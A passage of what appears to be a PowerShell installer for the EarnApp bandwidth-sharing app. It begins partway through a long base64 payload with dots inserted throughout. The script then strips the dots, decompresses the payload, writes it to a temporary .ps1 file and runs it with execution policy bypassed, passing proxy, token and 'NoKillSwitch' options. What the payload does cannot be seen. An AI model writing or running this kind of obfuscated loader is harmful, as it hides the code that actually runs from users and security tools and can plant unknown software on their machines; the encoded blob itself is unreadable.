mRGpK.fqegLJXsXymFT679.Vv5Isg0K3b4Z0ed7.XSyVMYNhNRGcRUSY.ofOgDkZNk7JpErdF.SaI6ARmlq2AgkTsB
./gTohLkTAMhchHCh.uOGv7O9KSKyPaZE9.0T2sfWTiGyX0NQWf.f47Rjz6o+xv+qFbs.It7jtyj15HmD2Mif.Xjg+
2ooMnUu4Sr9p.IiGUutUe9Aca7PXb.XYwHx94QoyH5Yc5m.wLyunCiesEQjzq4b.eLjiT1WAf3Elm7mM.H36UB8evW
enQvQLk.GHljjW2PBC28iQPD.ISN1pHE2kZB5meLn.DV1YvN3jSndD6699.U7muEkGXwfWXo6Vs.wvesfNTrHbKQWA
Ws.Ie16LNonsloaUGxJ.oW4vW7VUd7lsulgt.xBaW3VE7zKUpLEqS.eT1mupkVLaUcur2p.UrnbQ4FdSR+YrELq.KK
N4K3FYFQkfVq3e.RT0GrEmIqZ5L91QN.JTPmeKJg97pyn0Yv.73YpWksgpWCDLncN.VMtBocqEhA6z/Qo+.b4jqwEC
aCguJKACV.biCHG8f4xhXsnaBH.p5PbJ7919trnaF+O.rn8n/cK7woWD0/CW.byoudfEt7c2HKNiV.KUAAeHsftB3y
p6OV.2sJwNTltncO71drj.cbI4P8MaK1Z7eTun.altPnj/98dlW4dpt.JOnkj7CDQREq7Vfh.IfDy+0CD3rKnW1tG.
93iD2XGCTMw+hKOv.8IgiV406BnrggzPb.1DXq3+re+hHurT7n.rMVh4ZLi703fKVb5.V/vkmCcMjVxO6acw.WvWb3
VqBMT5xvHOG.OZv6PEgjsvyNbZ3n.J23nUfvg/KTd2v9n.YjdZ7rd7qItSdrlQ.cug6Q7Jo5I/IahN4.bLdabw2H4q
aoQPPV.tTLtXGsua8uSa2s3.Y8SclaQuiQ9U0wXk.B2UAvhlPqUAWMkZb.TPaM4QJgI0TVNV0r.U7JlzxKoHCqP3Pm
5.NyNVsDUmrc6dW2ut.mM1D40AL6YCkRxqV.xTwMxyed152j1gHs.ljFguYNCUaS9SO24.YTxKrK/h4Oi74Vw4.jGX
Wi66+cyB4A7lg.1gVKFSu+Qlri9CQI.F5rIoLjqLpto9XdA.0+8/b8FiRWfCemb3.cwPFdPyg7H7evrP5.2vOUqwKy
Now13RBL.UEUGAjhgsp+9yzfR.1ldXyQpaJ0es1JfB.t0XqVe2IAraFzsfJ.4WQViTzn7tyZqZOt.3c7Veklr/O/Qk
JDd.AgB5m2Pnwos22EUM.j/cO9xmZhzAMycJQ.3MvIMNzkK3hzhF86.AmOHOM6YBIoWfEi6.NuVWatW5screPPQf.7
7GYbJC4iTzHPNiZ.QAf5K5eLDJ5mTmap.lJMfaenZ/qbnO5sg.4WHP+cKzvvy8243F./1sO/Y3jYejQUkqK.x+9AOD
jjDGRG7tiZ.o2srndk6e+1AT+Jg.TJwZMnnOR0dQvzb4.T6nQkaoxtdytt/3O.q0dJXu1msvzSy6Np.7lZJGbbw0y7
F9NJa.F841GQNyhxdAEIET.1ug370xRF/KsXUx9.l6Z+C6sZj9lHB9cP.5qZRJK9Ojg+B/N47.Ptpn+PRRlcuapC1f
.j1t3NEo5dr6XN73r.gbi7lYbncBbB09Ji.+TN1w6tzGKbPRhb5.E1hR3FeEnZQSaVEX.Ghjc0wK8HaDMY8j6.YVzM
rJWnXIl4wGPp.q3Ive/Aqj5pMLSJU.qd3X9968FvjuV1T/.YUxagzQ4DD1FTNdq.bOtvgGYJD8N3Fcqd.J4X4NvTyc
yC8xI0B.oKzGkptqdb/D9lsH.rUPTfOThh1d2nd5f.tgXf1LYgm3e3N5xA.o7lpd9Oqyr/S7v6l.mPwr7a4t3auOvP
5K.+PpXwte/Er7+1yR8.TR1VAAL7bb7wJs8n.EJYSINWV8MHlosso.ixI6wcCP4Rot/VCP.3DmyX+g8+kMdkyfQ.Bx
R241/k6vAvOfOv.cEUVvKRybaueLkQ7.l7YL7P8A5jEy81Ln.R1w3LudKTPEr3xmx.mnjDxTRNSl+idJzE.HWVpDCD
cxR3AlbQk.2xl6F5hjRzdtIbMW.Jb95qDvrv8fu80+2./UzvuuGdyW1mlkRY.ATaqG7q1yAUu928C.6fwtY94oTzaL
pkwz.eeTqQIcCO5M+OcJj.UvmXG05re8BIo+eN.FGVA+5fh9EpVnyGI.RXSuHiO9D1/fweb8.5rk3hwCMfp2fZkwb.
AoxA1xm5rHPQXEMC.XnR0PhhPvYG7y5nz.X1g08eBO642nN3ty.JOsie9c62gkAM+ID.V/kJvSMd/3gGbUPX.JE+Q4
gScD8pDsejt.I+QIBS8DEKp8uNKo.mTOOfIGStDxazcwy.ltbQNorvMP7GUMos.UWDKHZP2ntoYNH1W.OTrM5sdOnR
xzYDb3.JmvBr3Z14nlrz+15.axfmrKVZvUefopyE.tWe85eXpaTVvJ2pz.3QQbnicVYWddFpg5.ceRiUoIkwMz6K9R
v.qRLkWXYexoEslCkR.AfgF59OAAj7B8M4x.l8c5egrxDn/Sf7BW.Enm9upbOPBppSUeZ.LJpkG41UolGY5tLA.GOY
Wb8j2THMolDRR.pid5mIde5DkzkVQ0.DSbkYlcb4ElnSZ68.tf975tmawsYw0s6z.clHyitCNrjxWiejw.sM1elQcE
Q8NOQxer.rsjyDEVjsHS59t+9.dv+0yz3UWuEoRg+h.Aw/1Spu9Eh7nKOqP.w1hrrP7O8eZ4Vj95.88pPW1sYwCxl6
2PV.mewIBaq5l/fbz1X3.dJV95Smh7r23CUrS.d1aKXe0bClfIDJO9.jZpifUo5kQRJ2abf.mEqd53uoeZCavE30.M
1TZjK40ewdP6dYC.FFv5ClIWOgloQLLE.UaCA2iwVrSF/WVT0.uPTicDpDutPp6zHU.3N+KOIQkWTpTB2mt.fGFTQX
yFkwlPcI2N.KjuDe7RM6xrP6Ipv.SfIin6JLOi2qAbn/.DFUOW+lTwpWHmIZ6.gQ+gXVuRxogKfo3N.tuI+tGjmGrF
E0/v1.3i+m4YsdXhc7vnCf.l8Zz0wBGCIXRwmXs.BXMkNwPNEAZVkPvS.8iXX6uU5Wr1gUW4A.V8DkRW9XhUQTY7EI
.04WQ+oFPhAmgQl23.EFjT6OWBBqFZweAa.6E4Y0uonx+BHLbrF.5Ce55JOdFV7OPlCr.mKQ6L/RdKYXyyb5C.+HFY
3DB85xb45U3G.9SbklbHBJr43YYpj.YZUGmzi+Rwroarp9.4rcl3ryAMd54Qzge.gtwosrpVZSRC6UpT.fHvNuGZMS
FcGAXcS.yg6cC1pwA2OmIMMw.zeGHUkwV1gHV/hhl.TUoallvrqJOtn9gv.7OU7JmCsydCSZ4Hx.zoYauWGrs8CezG
rG.IwGwUGQ5zpKjoA8/.ZRxY5O1KO2GiKpXG.usmPfSnlpEFQkZMC.2/AnUvjMsAd6a8Ie.JShzZj7XK2uAO3Sj.yX
w62+QQS6ZBHzOe.HsLNgNyMDO+Pb6lV./glON3Eu5HQzcc0o.9pimtmXEqhHK5Mrx.LKJINd/A9rJMZswY.JlukMcF
745DiObMK.mVopB6EclyxctfVq.KQE0gY+kkavuCJS5.eZMg3TICt1yNHB/e.zC1MEXTJ3J041AT1.ybA9xkDUW9Lm
4lsc.cRpfJ1miCUckPbwv.Ja9KxOUn3/UGEj+l.TAPJK96A5t50ZzhL.WRylXiQNrRUM3mHd.33775M3py9Oj1+y4.
f3zY6nd6rJIkSVZr.nMMwWJvksZwTnyvg.FGbOxPES8OFBwjkU.mcBTSmyTvtXJa2zB.0Tvx0NIyQrCbjL3w.4TszU
e+bE0ucXfHT.OYKlg53rsF77oN1r.dVhFhjM6fvWqs9dp.HbDr7fw426m2rY6E.4gdDeBtUCD+kSd6D.irrs6HaXN9
5QIdXq.OrvLH0rmgsnzL1zg.YUi3RV4Hd6nJJRiU.JpeGxlUdJqkRAfIF.fSa5GJTXNg3jioZc.1g2k1AaZdmzrDZ6
z.QlhMvUIz2T3uxNLp.Xj95DL+eVfX8FUfH.R1Q2Z7cskewMmjvj.+vUVTJt0JNSFGYji.NlhPuveJDJl9NF5j.Ndz
TnvcfN3toum4I.hB2w7Gjyu8m6qF/q.kfdjBWh45kTMCBNX.bRbbf2b6H5o/gLxG.mpGluI0TW0tLF+/G.0HqmjxS1
kepj4E6Y.eMNvuQ2GxtlAHwqq.eQMug5yjsbg/n5+O.VH8JdhaR9OWdyzE1.pWLb5ElZVu5RuWUa.PYYU0Oh7Zte5M
XXn.FO4uz+WTdzeERgEK.mmQvTmk9Eje94sHQ.jchqFjcrBkDr+WwH.rhSUWi7yF16IG0sW.bImI8q3veFdM0mAf.k
UsTYahUnMLmwgQM.ZpOroVw6KnfZm+z/.A6aqdhktmwEA
'@

$uid = [System.Guid]::NewGuid().ToString('N').Substring(0, 8)
$tmp = "$env:TEMP\earnapp-win-$uid.ps1"

try {
    $clean = $PAYLOAD -replace '[\.\s]', ''
    $bytes = [System.Convert]::FromBase64String($clean)
    $msIn  = New-Object System.IO.MemoryStream(, $bytes)
    $gz    = New-Object System.IO.Compression.GZipStream($msIn, [System.IO.Compression.CompressionMode]::Decompress)
    $msOut = New-Object System.IO.MemoryStream
    $gz.CopyTo($msOut)
    $gz.Dispose()
    $msIn.Dispose()
    $decoded = $msOut.ToArray()
    $msOut.Dispose()
    [System.IO.File]::WriteAllBytes($tmp, $decoded)
    Write-Host "[+] Decoded: $($decoded.Length) bytes" -ForegroundColor Green
} catch {
    Write-Host "[!] Decode gagal: $_" -ForegroundColor Red
    Remove-Item $tmp -Force -EA SilentlyContinue
    exit 1
}

Write-Host "[*] Menjalankan installer..." -ForegroundColor Yellow
Write-Host ""

$ErrorActionPreference = "Continue"
try {
    $fwd = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $tmp)
    if ($ProxyInput)       { $fwd += @("-ProxyInput", $ProxyInput) }
    if ($EarnAppToken)     { $fwd += @("-EarnAppToken", $EarnAppToken) }
    if ($AuthMethod)       { $fwd += @("-AuthMethod", $AuthMethod) }
    if ($DeviceName)       { $fwd += @("-DeviceName", $DeviceName) }
    if ($ForceReconfigure) { $fwd += "-ForceReconfigure" }
    if ($NewNode)          { $fwd += "-NewNode" }
    if ($NoKillSwitch)     { $fwd += "-NoKillSwitch" }
    & "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" @fwd
    exit $LASTEXITCODE
} finally {
    Remove-Item $tmp -Force -EA SilentlyContinue
}
